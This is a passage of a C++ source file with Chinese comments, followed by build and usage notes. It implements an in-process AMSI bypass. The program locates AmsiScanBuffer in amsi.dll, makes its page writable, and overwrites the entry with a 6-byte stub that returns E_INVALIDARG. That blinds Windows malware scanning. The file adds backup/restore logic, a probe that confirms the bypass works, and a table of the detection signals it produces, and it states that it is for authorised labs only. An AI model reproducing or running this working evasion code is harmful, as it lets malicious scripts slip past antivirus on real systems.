        if (s_.compare(pos_, 4, "true") == 0) { pos_ += 4; return true; }
        if (s_.compare(pos_, 5, "false") == 0) { pos_ += 5; return true; }
        if (s_.compare(pos_, 4, "null") == 0) { pos_ += 4; return true; }
        if (pos_ < s_.size() && s_[pos_] == '-') ++pos_;
        if (pos_ >= s_.size()) return fail("truncated number");
        if (s_[pos_] == '0') ++pos_;
        else if (s_[pos_] >= '1' && s_[pos_] <= '9') while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        else return fail("invalid number");
        for (int part = 0; part < 2; ++part) {
            char mark = part == 0 ? '.' : (pos_ < s_.size() && (s_[pos_] == 'e' || s_[pos_] == 'E') ? s_[pos_] : 0);
            if (!mark) continue;
            ++pos_;
            if (pos_ < s_.size() && (s_[pos_] == '+' || s_[pos_] == '-')) ++pos_;
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return fail("invalid fraction/exponent");
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        return true;
    }
};
// ---------------- 文件读取与备份 ----------------
enum class FileResult { Ok, NotFound, AccessDenied, InvalidPath, TooLarge, IoError };
FileResult read_file_limited(const std::wstring& path, size_t max_bytes, std::vector<uint8_t>& out, DWORD& winerr) {
    out.clear(); winerr = 0;
    if (path.empty() || path.size() > kMaxPathChars) { winerr = ERROR_INVALID_PARAMETER; return FileResult::InvalidPath; }
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        winerr = GetLastError();  // 立即保存，后续 API 会覆盖 GetLastError
        if (winerr == ERROR_FILE_NOT_FOUND || winerr == ERROR_PATH_NOT_FOUND) return FileResult::NotFound;
        if (winerr == ERROR_ACCESS_DENIED) return FileResult::AccessDenied;
        return FileResult::IoError;
    }
    struct Closer { HANDLE h; ~Closer() { if (h != INVALID_HANDLE_VALUE) CloseHandle(h); } } closer{h};
    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0) { winerr = GetLastError(); return FileResult::IoError; }
    if (static_cast<uint64_t>(sz.QuadPart) > max_bytes) return FileResult::TooLarge;
    out.resize(static_cast<size_t>(sz.QuadPart));
    size_t done = 0;
    while (done < out.size()) {
        DWORD want = static_cast<DWORD>(std::min<size_t>(out.size() - done, 1u << 20)), got = 0;
        if (!ReadFile(h, out.data() + done, want, &got, nullptr)) { winerr = GetLastError(); out.clear(); return FileResult::IoError; }
        if (got == 0) { winerr = ERROR_HANDLE_EOF; out.clear(); return FileResult::IoError; }
        done += got;
    }
    return FileResult::Ok;
}
bool write_text_file(const std::wstring& path, const std::string& text, DWORD& winerr) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { winerr = GetLastError(); return false; }
    struct Closer { HANDLE h; ~Closer() { CloseHandle(h); } } closer{h};
    size_t done = 0;
    while (done < text.size()) {
        DWORD want = static_cast<DWORD>(std::min<size_t>(text.size() - done, 1u << 20)), wrote = 0;
        if (!WriteFile(h, text.data() + done, want, &wrote, nullptr) || wrote == 0) { winerr = GetLastError(); return false; }
        done += wrote;
    }
    if (!FlushFileBuffers(h)) { winerr = GetLastError(); return false; }
    return true;
}
enum class BackupResult { Ok, NotFound, AccessDenied, BadFormat, IoError };
BackupResult read_backup_orig(const std::wstring& path, std::array<uint8_t, kPatchLen>& out, DWORD& winerr) {
    std::vector<uint8_t> data;
    FileResult fr = read_file_limited(path, kMaxBackupBytes, data, winerr);
    if (fr == FileResult::NotFound || fr == FileResult::InvalidPath) return BackupResult::NotFound;
    if (fr == FileResult::AccessDenied) return BackupResult::AccessDenied;
    if (fr != FileResult::Ok || data.empty()) return BackupResult::IoError;
    std::string text(reinterpret_cast<const char*>(data.data()), data.size());
    if (!is_valid_utf8(text)) return BackupResult::BadFormat;
    size_t pos = 0;
    while (pos < text.size()) {
        size_t eol = text.find('\n', pos);
        std::string line = text.substr(pos, eol == std::string::npos ? eol : eol - pos);
        if (!line.empty() && line.back() == '\r') line.pop_back();
        if (line.compare(0, 9, "orig_hex=") == 0)
            return parse_hex_bytes(line.substr(9), out.data(), kPatchLen) ? BackupResult::Ok : BackupResult::BadFormat;
        if (eol == std::string::npos) break;
        pos = eol + 1;
    }
    return BackupResult::BadFormat;  // 文件存在但没有合法的 orig_hex 行
}
// ---------------- 磁盘 PE32+ 导出表定位（供 --restore 兜底与差异比对） ----------------
uint16_t rd16(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint16_t>(b[o] | (static_cast<unsigned>(b[o + 1]) << 8)); }
uint32_t rd32(const std::vector<uint8_t>& b, size_t o) {
    return static_cast<uint32_t>(b[o]) | (static_cast<uint32_t>(b[o + 1]) << 8) | (static_cast<uint32_t>(b[o + 2]) << 16) | (static_cast<uint32_t>(b[o + 3]) << 24);
}
bool disk_export_bytes(const std::wstring& path, const char* name,
                       std::array<uint8_t, kPatchLen>& out, uint32_t& out_rva, std::string& err) {
    std::vector<uint8_t> b; DWORD winerr = 0;
    if (read_file_limited(path, kMaxDllBytes, b, winerr) != FileResult::Ok) { err = err_win("E_VERIFY", "cannot read disk amsi.dll", winerr); return false; }
    if (b.size() < 0x40 || b[0] != 'M' || b[1] != 'Z') { err = "no MZ header"; return false; }
    uint32_t pe = rd32(b, 0x3C);
    if (static_cast<size_t>(pe) + 24 > b.size() || b[pe] != 'P' || b[pe + 1] != 'E') { err = "bad PE header"; return false; }
    size_t coff = static_cast<size_t>(pe) + 4, opt = coff + 20;
    uint16_t nsec = rd16(b, coff + 2), optsz = rd16(b, coff + 16);
    // PE32+ 可选头偏移 112/116 为导出目录 RVA/Size；本卡只服务 x64。
    if (optsz < 120 || opt + optsz > b.size() || rd16(b, opt) != 0x20B) { err = "not PE32+"; return false; }
    uint32_t exp_rva = rd32(b, opt + 112), exp_size = rd32(b, opt + 116);
    if (exp_rva == 0 || exp_size < 40) { err = "no export directory"; return false; }
    size_t sect = opt + optsz;
    if (sect + static_cast<size_t>(nsec) * 40 > b.size()) { err = "bad section table"; return false; }
    // RVA → 文件偏移：逐节检查虚拟跨度与原始文件字节是否足够。
    auto rva_to_off = [&](uint32_t rva, size_t need, size_t& off) -> bool {
        for (uint16_t i = 0; i < nsec; ++i) {
            size_t s = sect + static_cast<size_t>(i) * 40;
            uint32_t vs = rd32(b, s + 8), va = rd32(b, s + 12), rs = rd32(b, s + 16), rp = rd32(b, s + 20);
            uint64_t delta = rva >= va ? static_cast<uint64_t>(rva) - va : 0xFFFFFFFFFFFFFFFFull;
            uint64_t fo = static_cast<uint64_t>(rp) + delta;
            if (rva >= va && delta + need <= std::max<uint64_t>(vs, rs) && delta + need <= rs && fo + need <= b.size()) {
                off = static_cast<size_t>(fo); return true;
            }
        }
        return false;
    };
    size_t eo = 0;
    if (!rva_to_off(exp_rva, 40, eo)) { err = "export directory not mapped"; return false; }
    // IMAGE_EXPORT_DIRECTORY: +24 NumberOfNames, +28 AddressOfFunctions, +32 AddressOfNames, +36 AddressOfNameOrdinals
    uint32_t nn = rd32(b, eo + 24), frva = rd32(b, eo + 28), nrva = rd32(b, eo + 32), orva = rd32(b, eo + 36);
    if (nn == 0 || nn > 65536) { err = "bad export count"; return false; }
    for (uint32_t i = 0; i < nn; ++i) {
        uint64_t nr = static_cast<uint64_t>(nrva) + static_cast<uint64_t>(i) * 4;
        if (nr > 0xFFFFFFFFull) break;
        size_t po = 0, so = 0;
        if (!rva_to_off(static_cast<uint32_t>(nr), 4, po) || !rva_to_off(rd32(b, po), 1, so)) continue;
        size_t end = so;
        while (end < b.size() && b[end] != 0 && end - so < 256) ++end;
        if (end >= b.size() || std::strcmp(reinterpret_cast<const char*>(b.data() + so), name) != 0) continue;
        uint64_t oe = static_cast<uint64_t>(orva) + static_cast<uint64_t>(i) * 2;
        uint64_t fs = static_cast<uint64_t>(frva) + static_cast<uint64_t>(rd16(b, po)) * 4;
        if (oe > 0xFFFFFFFFull || !rva_to_off(static_cast<uint32_t>(oe), 2, po)) { err = "ordinal table not mapped"; return false; }
        if (fs > 0xFFFFFFFFull || !rva_to_off(static_cast<uint32_t>(fs), 4, po)) { err = "function table not mapped"; return false; }
        uint32_t func_rva = rd32(b, po); size_t co = 0;
        if (!rva_to_off(func_rva, kPatchLen, co)) { err = "export code not mapped"; return false; }
        std::copy(b.begin() + co, b.begin() + co + kPatchLen, out.begin());
        out_rva = func_rva; return true;
    }
    err = "export not found"; return false;
}
// ---------------- 配置合并与命令行（D02 第 3 节） ----------------
struct Options {
    bool help = false, selftest = false, restore = false, probe = false;
    std::string log_level, backup;
};
int load_json_config(const std::string& path, bool explicit_path, std::string& json_level, size_t& unknown) {
    std::wstring wp; std::vector<uint8_t> data; DWORD winerr = 0;
    if (!utf8_to_wide(path, wp)) { emit_log("ERROR", "config.load", 1, "config path invalid UTF-8", err_code("E_ARG", "config path")); return 1; }
    FileResult fr = read_file_limited(wp, kMaxConfigBytes, data, winerr);
    if (fr == FileResult::NotFound) {
        if (explicit_path) { emit_log("ERROR", "config.load", 1, "explicit config file not found", err_code("E_ARG", "config file not found")); return 1; }
        return 0;  // 默认路径不存在时跳过文件层
    }
    if (fr == FileResult::AccessDenied) { emit_log("ERROR", "config.load", 4, "config file not readable", err_win("E_PERM", "config access denied", winerr)); return 4; }
    if (fr == FileResult::InvalidPath) { emit_log("ERROR", "config.load", 1, "config path exceeds 260 chars", err_code("E_ARG", "config path")); return 1; }
    if (fr != FileResult::Ok || data.empty()) { emit_log("ERROR", "config.load", 3, "config empty or unreadable", err_code("E_JSON", "empty JSON document")); return 3; }
    std::string text(reinterpret_cast<const char*>(data.data()), data.size());
    bool bad = (data.size() >= 3 && data[0] == 0xEF && data[1] == 0xBB && data[2] == 0xBF) || !is_valid_utf8(text);
    if (bad) { emit_log("ERROR", "config.load", 3, "config has BOM or invalid UTF-8", err_code("E_JSON", "invalid encoding")); return 3; }
    std::map<std::string, std::string> fields; std::string perr;
    if (!JsonReader(text).parse_top(fields, {"log_level"}, unknown, perr)) {
        emit_log("ERROR", "config.load", 3, "config JSON rejected: " + perr, err_code("E_JSON", perr)); return 3;
    }
    auto it = fields.find("log_level");
    if (it != fields.end()) {
        if (it->second.size() == 1 && it->second[0] == '\1') {
            emit_log("ERROR", "config.load", 3, "log_level in config is not a string", err_code("E_VERIFY", "log_level type mismatch")); return 3;
        }
        json_level = it->second;
    }
    return 0;
}
int resolve_options(int argc, char** argv, Options& opt) {
    bool has_config = false, has_level = false, has_backup = false, selftest = false, restore = false, probe = false;
    std::string cfg = CSKF_CONFIG_DEFAULT, cli_level, cli_backup;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i], name = a, val;
        if (a == "--help" || a == "-h") { opt.help = true; continue; }
        if (a == "--selftest") { selftest = true; continue; }
        if (a == "--restore") { restore = true; continue; }
        if (a == "--probe") { probe = true; continue; }
        size_t eq = a.find('=');
        if (eq != std::string::npos) { name = a.substr(0, eq); val = a.substr(eq + 1); }
        bool known = (name == "--config" || name == "--log-level" || name == "--backup");
        if (!known || (eq == std::string::npos && i + 1 >= argc) ||
            (eq != std::string::npos && val.empty())) {
            emit_log("ERROR", "fatal", 1, "bad argument: " + name, err_code("E_ARG", "argument")); return 1;
        }
        if (eq == std::string::npos) val = argv[++i];
        if (val.empty()) { emit_log("ERROR", "fatal", 1, "empty value for " + name, err_code("E_ARG", "empty value")); return 1; }
        if (name == "--config") { cfg = val; has_config = true; }
        else if (name == "--log-level") { cli_level = val; has_level = true; }
        else { cli_backup = val; has_backup = true; }
    }
    if (opt.help) { std::printf(
        "AmsiScanBuffer补丁 (R-C2X-29) - 仅限已授权隔离靶场\n"
        "用法: AmsiScanBuffer补丁 [--config <file>] [--log-level DEBUG|INFO|WARN|ERROR]\n"
        "      [--backup <file>] [--selftest] [--restore] [--probe] [--help]\n"
        "环境变量: CSKF_CONFIG, CSKF_LOG_LEVEL | 退出码: 0 成功 1 参数 2 内部 3 校验 4 权限\n"); return 0; }
    opt.selftest = selftest; opt.restore = restore; opt.probe = probe && !selftest && !restore;
    bool explicit_config = has_config;
    if (!has_config) if (const char* e = std::getenv("CSKF_CONFIG")) if (e[0]) { cfg = e; explicit_config = true; }
    std::string json_level; size_t unknown = 0;
    int rc = load_json_config(cfg, explicit_config, json_level, unknown);
    if (rc != 0) return rc;
    if (unknown) emit_log("WARN", "config.unknown", 0, "unknown JSON fields ignored: count=" + std::to_string(unknown));
    // <LOG_LEVEL> 合并优先级：命令行 > CSKF_LOG_LEVEL > JSON log_level > 编译期宏。
    opt.log_level = log_level_valid(json_level) ? json_level : CSKF_LOG_LEVEL_DEFAULT;
    if (const char* e = std::getenv("CSKF_LOG_LEVEL")) if (e[0]) opt.log_level = e;
    if (has_level) opt.log_level = cli_level;
    if (!log_level_valid(opt.log_level)) { emit_log("ERROR", "fatal", 1, "invalid LOG_LEVEL", err_code("E_ARG", "LOG_LEVEL enum")); return 1; }
    g_log_level = level_value(opt.log_level);
    opt.backup = has_backup ? cli_backup : kDefaultBackup;
    std::wstring bw;
    if (!utf8_to_wide(opt.backup, bw) || bw.size() > kMaxPathChars) {
        emit_log("ERROR", "fatal", 1, "backup path invalid", err_code("E_ARG", "backup path")); return 1;
    }
    emit_log("INFO", "config.loaded", 0, "config loaded: log_level=" + opt.log_level +
             " selftest=" + std::to_string(selftest ? 1 : 0) +
             " restore=" + std::to_string(restore ? 1 : 0) +
             " probe=" + std::to_string(opt.probe ? 1 : 0));
    return 0;
}
// ---------------- 页保护守卫与字节写入 ----------------
// restore_protect 取 VirtualQuery 的基线值；即使上次异常把页留在 RWX，回滚也回到 RX。
class ProtectGuard {
public:
    ProtectGuard(uint8_t* a, size_t n) : a_(a), n_(n) {}
    ~ProtectGuard() {
        if (active_) {
            DWORD tmp = 0;
            if (!VirtualProtect(a_, n_, restore_, &tmp))
                emit_log("ERROR", "patch.protect", 2, "destructor rollback: VirtualProtect restore failed",
                         err_win("E_INTERNAL", "VirtualProtect", GetLastError()));
        }
    }
    ProtectGuard(const ProtectGuard&) = delete;
    ProtectGuard& operator=(const ProtectGuard&) = delete;
    bool enter(DWORD restore, DWORD& winerr) {
        restore_ = restore; DWORD seen = 0;
        // 页保护按 4 KiB 粒度改动；ERROR_ACCESS_DENIED 表示可能被 CFG/CIG/ACG 或 EDR 保护。
        if (!VirtualProtect(a_, n_, PAGE_EXECUTE_READWRITE, &seen)) { winerr = GetLastError(); return false; }
        active_ = true; return true;
    }
    bool commit(DWORD& winerr) {
        DWORD tmp = 0;
        if (!VirtualProtect(a_, n_, restore_, &tmp)) { winerr = GetLastError(); return false; }
        active_ = false; return true;
    }
private:
    uint8_t* a_; size_t n_; DWORD restore_ = 0; bool active_ = false;
};
// 写入 bytes 并刷指令缓存、恢复基线保护、回读校验；失败时由调用方用原字节回滚。
bool apply_bytes(uint8_t* addr, const uint8_t* bytes, size_t len, DWORD baseline,
                 DWORD& winerr, const char* prefix, int& rc, std::string& err) {
    ProtectGuard g(addr, len);
    if (!g.enter(baseline, winerr)) {
        rc = (winerr == ERROR_ACCESS_DENIED) ? 4 : 2;  // 4=E_PERM，2=E_INTERNAL
        err = err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "VirtualProtect RWX", winerr);
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "VirtualProtect to RWX failed", err);
        return false;
    }
    // volatile 逐字节写，避免编译器优化掉对代码页的写入；屏障保证写先于 FlushInstructionCache。
    volatile uint8_t* dst = reinterpret_cast<volatile uint8_t*>(addr);
    for (size_t i = 0; i < len; ++i) dst[i] = bytes[i];
    std::atomic_thread_fence(std::memory_order_seq_cst);
    if (!FlushInstructionCache(GetCurrentProcess(), addr, len)) {
        winerr = GetLastError(); rc = 2; err = err_win("E_INTERNAL", "FlushInstructionCache", winerr);
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "FlushInstructionCache failed", err);
        return false;  // 析构函数恢复保护；内存仍是新字节，由调用方回滚
    }
    if (!g.commit(winerr)) {
        rc = 2; err = err_win("E_INTERNAL", "VirtualProtect restore", winerr);
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "VirtualProtect restore failed", err);
        return false;
    }
    if (std::memcmp(addr, bytes, len) != 0) {
        rc = 3; err = err_code("E_VERIFY", "post-write byte comparison mismatch");
        emit_log("ERROR", std::string(prefix) + ".protect", rc, "memory bytes differ from requested bytes", err);
        return false;
    }
    emit_log("INFO", std::string(prefix) + ".applied", 0,
             "entry bytes written and verified; protection restored to " + hex_dw(baseline),
             std::string(), static_cast<int>(len));
    return true;
}
// ---------------- 探针与卸载守卫 ----------------
using PfnAmsiInitialize = HRESULT (WINAPI *)(LPCWSTR, void**);
using PfnAmsiScanBuffer = HRESULT (WINAPI *)(void*, PVOID, ULONG, LPCWSTR, void*, int*);
using PfnAmsiUninitialize = void (WINAPI *)(void*);
struct ProbeContext {
    void* ctx = nullptr; PfnAmsiUninitialize uninit = nullptr; bool active = false;
    ~ProbeContext() { if (active && uninit && ctx) uninit(ctx); }  // 退出前释放 AMSI 上下文
};
// ---------------- 主流程 ----------------
int run(int argc, char** argv) {
    Options opt;
    int rc = resolve_options(argc, argv, opt);
    if (rc != 0 || opt.help) return rc;
    const std::string patch_hex = hex_bytes(kPatchBytes, kPatchLen);
    if (opt.selftest) {
        // 离线自检：只解析占位符并输出将要修改的字节与长度，不加载模块、不改内存。
        emit_log("INFO", "selftest.begin", 0, "offline self-test: parse placeholders only");
        std::printf("selftest ok: target=amsi!%s patch_len=%zu patch_hex=%s return_hresult=0x%08X log_level=%s restore=%d probe=%d\n",
                    kExportName, kPatchLen, patch_hex.c_str(), kEInvalidArg,
                    opt.log_level.c_str(), opt.restore ? 1 : 0, opt.probe ? 1 : 0);
        emit_log("INFO", "selftest.ok", 0, "planned patch: " + std::string(kExportName) + " len=" + std::to_string(kPatchLen) + " hex=" + patch_hex, std::string(), static_cast<int>(kPatchLen));
        return 0;
    }
    // x64 前提：x86 需 8 字节 ret 0x18 桩，不能套用本补丁。
    if (sizeof(void*) != 8 ||
#if !defined(_M_X64) && !defined(__x86_64__)
        true ||
#endif
        false) { emit_log("ERROR", "fatal", 3, "x64 build required", err_code("E_VERIFY", "architecture mismatch")); return 3; }
    wchar_t sysdir[MAX_PATH]; UINT nsys = GetSystemDirectoryW(sysdir, MAX_PATH);
    if (nsys == 0 || nsys >= MAX_PATH) { emit_log("ERROR", "fatal", 2, "GetSystemDirectoryW failed", err_win("E_INTERNAL", "GetSystemDirectoryW", GetLastError())); return 2; }
    const std::wstring disk_amsi = std::wstring(sysdir, nsys) + L"\\amsi.dll";
    // 步骤 1：LoadLibraryW("amsi.dll") 与 GetProcAddress("AmsiScanBuffer")。
    HMODULE h_amsi = LoadLibraryW(kAmsiModule);
    if (!h_amsi) { emit_log("ERROR", "fatal", 2, "LoadLibraryW(amsi.dll) failed", err_win("E_INTERNAL", "LoadLibraryW", GetLastError())); return 2; }
    struct ModuleGuard { HMODULE h; ~ModuleGuard() { if (h) FreeLibrary(h); } } mg{h_amsi};
    // 不带绝对路径的 LoadLibraryW 存在搜索顺序风险，核对路径必须为 System32 下的 amsi.dll。
    wchar_t loaded[MAX_PATH]; DWORD got = GetModuleFileNameW(h_amsi, loaded, MAX_PATH);
    if (got == 0 || got >= MAX_PATH || !equals_ignore_ascii_case(std::wstring(loaded, got), disk_amsi)) {
        emit_log("ERROR", "module.reject", 3, "resolved amsi.dll is not System32 image; refusing", err_code("E_VERIFY", "unexpected module path")); return 3;
    }
    emit_log("INFO", "module.loaded", 0, "amsi.dll loaded from System32: " + hex_ptr(h_amsi));
    FARPROC proc = GetProcAddress(h_amsi, kExportName);
    if (!proc) { emit_log("ERROR", "fatal", 2, "GetProcAddress(AmsiScanBuffer) failed", err_win("E_INTERNAL", "GetProcAddress", GetLastError())); return 2; }
    uint8_t* addr = reinterpret_cast<uint8_t*>(proc);
    uint32_t rva = static_cast<uint32_t>(reinterpret_cast<uintptr_t>(addr) - reinterpret_cast<uintptr_t>(h_amsi));
    emit_log("INFO", "export.resolved", 0, std::string(kExportName) + " resolved: " + hex_ptr(addr) + " rva=" + hex_dw(rva));
    // 步骤 2：VirtualQuery 基线，拒绝非映像页与不足 6 字节的区域。
    MEMORY_BASIC_INFORMATION mbi; std::memset(&mbi, 0, sizeof(mbi));
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) != sizeof(mbi) || mbi.Type != MEM_IMAGE ||
        mbi.RegionSize < kPatchLen || mbi.Protect == PAGE_NOACCESS) {
        emit_log("ERROR", "fatal", 3, "unexpected memory region for AmsiScanBuffer",
                 err_win("E_VERIFY", "VirtualQuery baseline", GetLastError())); return 3;
    }
    DWORD baseline = mbi.Protect;
    emit_log("INFO", "query.ok", 0, "baseline: Type=MEM_IMAGE Protect=" + hex_dw(baseline) +
             " RegionSize=" + hex_dw(static_cast<unsigned long>(mbi.RegionSize)));
    // 从磁盘 System32\amsi.dll 的 PE 导出表重算原字节：--restore 兜底与差异告警依据。
    std::array<uint8_t, kPatchLen> disk_orig{}; uint32_t disk_rva = 0; std::string disk_err;
    bool have_disk = disk_export_bytes(disk_amsi, kExportName, disk_orig, disk_rva, disk_err);
    if (have_disk && disk_rva == rva)
        emit_log("INFO", "disk.orig", 0, "disk entry=" + hex_bytes(disk_orig.data(), kPatchLen) + " rva=" + hex_dw(disk_rva));
    else
        emit_log("WARN", "disk.orig", 3, have_disk ? "RVA differs from disk image" : ("cannot derive disk bytes: " + disk_err));
    // 步骤 3：保存函数入口原 6 字节；备份路径校验后先落盘，再改内存。
    std::array<uint8_t, kPatchLen> orig_mem{}; std::memcpy(orig_mem.data(), addr, kPatchLen);
    std::wstring bw;
    if (!utf8_to_wide(opt.backup, bw) || bw.size() > kMaxPathChars) {
        emit_log("ERROR", "fatal", 1, "backup path invalid", err_code("E_ARG", "backup path")); return 1;
    }
    DWORD winerr = 0;
    // ---------------- --restore：恢复入口原字节 ----------------
    if (opt.restore) {
        std::array<uint8_t, kPatchLen> desired{};
        BackupResult br = read_backup_orig(bw, desired, winerr);
        if (br == BackupResult::NotFound && have_disk) {
            desired = disk_orig;  // 备份缺失时回退到磁盘 System32 导出字节
            emit_log("WARN", "backup.read", 3, "backup missing; falling back to disk export bytes");
        } else if (br == BackupResult::Ok) {
            emit_log("INFO", "backup.read", 0, "original bytes from backup=" + hex_bytes(desired.data(), kPatchLen));
        } else {
            int rrc = br == BackupResult::AccessDenied ? 4 : 3;
            std::string msg = br == BackupResult::NotFound ? "no backup file and disk export unavailable" : "backup file malformed or unreadable";
            emit_log("ERROR", "fatal", rrc, msg, err_code(rrc == 4 ? "E_PERM" : "E_VERIFY", "restore source"));
            return rrc;
        }
        if (std::memcmp(orig_mem.data(), desired.data(), kPatchLen) == 0) {
            emit_log("INFO", "restore.not_needed", 0, "entry already equals original bytes"); return 0;
        }
        // 内存不是已知补丁字节且没有显式备份时拒绝写回，避免冲掉其它产品的钩子。
        if (br == BackupResult::NotFound && std::memcmp(orig_mem.data(), kPatchBytes, kPatchLen) != 0) {
            emit_log("ERROR", "restore.unknown_bytes", 3, "entry is neither original nor known patch; refusing",
                     err_code("E_VERIFY", "unknown entry bytes")); return 3;
        }
        int rrc = 0; std::string rerr;
        if (!apply_bytes(addr, desired.data(), kPatchLen, baseline, winerr, "restore", rrc, rerr)) {
            emit_log("ERROR", "fatal", rrc, "restore failed", rerr); return rrc;
        }
        emit_log("INFO", "restore.applied", 0, "entry restored to " + hex_bytes(desired.data(), kPatchLen));
        return 0;
    }
    // ---------------- 补丁模式 ----------------
    if (std::memcmp(orig_mem.data(), kPatchBytes, kPatchLen) == 0) {
        emit_log("WARN", "patch.already_patched", 0, "entry already equals E_INVALIDARG stub; no write"); return 0;
    }
    if (have_disk && std::memcmp(orig_mem.data(), disk_orig.data(), kPatchLen) != 0)
        emit_log("WARN", "patch.memory_diff", 0, "in-memory entry differs from disk image (possible hook or prior patch)");
    char text[512];
    std::snprintf(text, sizeof(text),
                  "version=1\nexport=%s\naddress=%s\nrva=%s\norig_hex=%s\npatch_hex=%s\nprotect=%s\n",
                  kExportName, hex_ptr(addr).c_str(), hex_dw(rva).c_str(),
                  hex_bytes(orig_mem.data(), kPatchLen).c_str(), patch_hex.c_str(), hex_dw(baseline).c_str());
    if (!write_text_file(bw, text, winerr)) {
        int brc = (winerr == ERROR_ACCESS_DENIED) ? 4 : 2;
        emit_log("ERROR", "fatal", brc, "backup write failed; memory untouched",
                 err_win(brc == 4 ? "E_PERM" : "E_INTERNAL", "write backup", winerr));
        return brc;  // 备份先落盘：失败时完全不碰 amsi.dll
    }
    emit_log("INFO", "backup.written", 0, "original bytes saved before patch", std::string(), static_cast<int>(kPatchLen));
    // 步骤 4：写补丁；modified 置位后任何异常/校验失败都必须用 orig_mem 回滚。
    bool modified = false, probe_armed = false;
    ProbeContext probe_ctx;
    try {
        if (opt.probe) {
            // 补丁前建立合法上下文，避免向未打补丁的 AmsiScanBuffer 传空上下文得到假阳性。
            auto init = reinterpret_cast<PfnAmsiInitialize>(GetProcAddress(h_amsi, "AmsiInitialize"));
            auto uninit = reinterpret_cast<PfnAmsiUninitialize>(GetProcAddress(h_amsi, "AmsiUninitialize"));
            void* ctx = nullptr;
            if (init && uninit && SUCCEEDED(init(L"CSKF-Lab-Probe", &ctx)) && ctx) {
                probe_ctx.ctx = ctx; probe_ctx.uninit = uninit; probe_ctx.active = true; probe_armed = true;
                emit_log("INFO", "probe.init", 0, "AmsiInitialize succeeded for probe");
            } else emit_log("WARN", "probe.init", 3, "AMSI probe unavailable; probe skipped");
        }
        int prc = 0; std::string perr;
        if (!apply_bytes(addr, kPatchBytes, kPatchLen, baseline, winerr, "patch", prc, perr))
            throw PatchError(prc, perr, "patch write failed");
        modified = true;
        if (probe_armed) {
            // 无害 ASCII 串；补丁桩不读参数，仅核对返回 0x80070057 且哨兵 result 未被写。
            const char benign[] = "cskf-lab-probe-content";
            int result = 0x12345678;
            auto scan = reinterpret_cast<PfnAmsiScanBuffer>(GetProcAddress(h_amsi, kExportName));
            HRESULT hr = scan(probe_ctx.ctx, const_cast<char*>(benign),
                              static_cast<ULONG>(sizeof(benign) - 1), L"cskf-lab-probe", nullptr, &result);
            if (static_cast<uint32_t>(hr) != kEInvalidArg || result != 0x12345678)
                throw PatchError(3, err_code("E_VERIFY", "probe did not observe E_INVALIDARG stub"), "patch probe failed");
            emit_log("INFO", "probe.check", 0, "probe returned 0x80070057 and result sentinel unchanged");
        }
        return 0;
    } catch (const std::exception& ex) {
        const PatchError* pe = dynamic_cast<const PatchError*>(&ex);
        int code = pe ? pe->rc : 2;
        std::string detail = pe ? pe->err : err_code("E_INTERNAL", "std::exception");
        if (modified) {
            int rrc = 0; std::string rerr; DWORD rb_err = 0;
            if (!apply_bytes(addr, orig_mem.data(), kPatchLen, baseline, rb_err, "patch.rollback", rrc, rerr)) {
                emit_log("ERROR", "patch.rollback", rrc, "exception rollback failed; use --restore or restart lab process", rerr);
                return rrc;
            }
            emit_log("WARN", "patch.rollback", code, "rolled back original entry bytes: " + one_line(ex.what(), 120), detail);
        }
        emit_log("ERROR", "fatal", code, one_line(ex.what(), 200), detail);
        return code;
    }
}
}  // namespace
int main(int argc, char** argv) { return run(argc, argv); }
```
条件：仅在已授权隔离靶场、自有测试虚拟机或自建测试进程内使用；先用 `--selftest` 离线确认将要修改的字节与长度，再用 `--restore` 验证恢复路径；不得对系统关键进程、第三方进程、生产主机或他人设备运行，不跨进程注入，不改磁盘 `amsi.dll`，不把真实恶意代码或第三方绕过工具送入靶场。
检测/噪声：本进程内 `VirtualProtect`/字节写入不产生 Sysmon 10（`ProcessAccess`），但可被 `Microsoft-Windows-PowerShell/Analytic` 的 `Amsi_Init`（`AmsiScanBuffer-0x80070057`）、`amsi.dll` 入口字节与磁盘映像差异、ETW-TI 的保护/写入事件及 EDR 内存扫描观察到；`LoadLibraryW` 可能触发 Sysmon 7（`ImageLoad`），`--probe` 会触发一次 `AmsiInitialize` 与无害扫描调用；具体事件与字段见「对应检测观测」，`stderr` 日志属本机自产留痕。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS AmsiScanBuffer补丁.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `AmsiScanBuffer补丁.exe`，编译产物不提交；MinGW-w64 语法检查：`g++ -std=c++17 -Wall -Wextra -fsyntax-only AmsiScanBuffer补丁.cpp`）。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不加载模块 | 0 | `E_OK` |
| `--selftest` | 只做四层配置合并、JSON/路径校验与日志格式自检，`stdout` 输出 `target=amsi!AmsiScanBuffer patch_len=6 patch_hex=B8 57 00 07 80 C3 return_hresult=0x80070057`；不调用 `LoadLibraryW`/`VirtualProtect`，不修改任何内存 | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正常补丁 | 解析 System32 `amsi.dll` → `VirtualQuery` 基线 → 保存原字节并写备份 → `VirtualProtect(0x40)` → 写 6 字节 → `FlushInstructionCache` → 恢复基线保护 → 回读校验；`--probe` 时返回 `0x80070057` 且 `*result` 哨兵未变 | 0 | `E_OK`（`module.loaded`/`export.resolved`/`backup.written`/`patch.applied`/`probe.check`） |
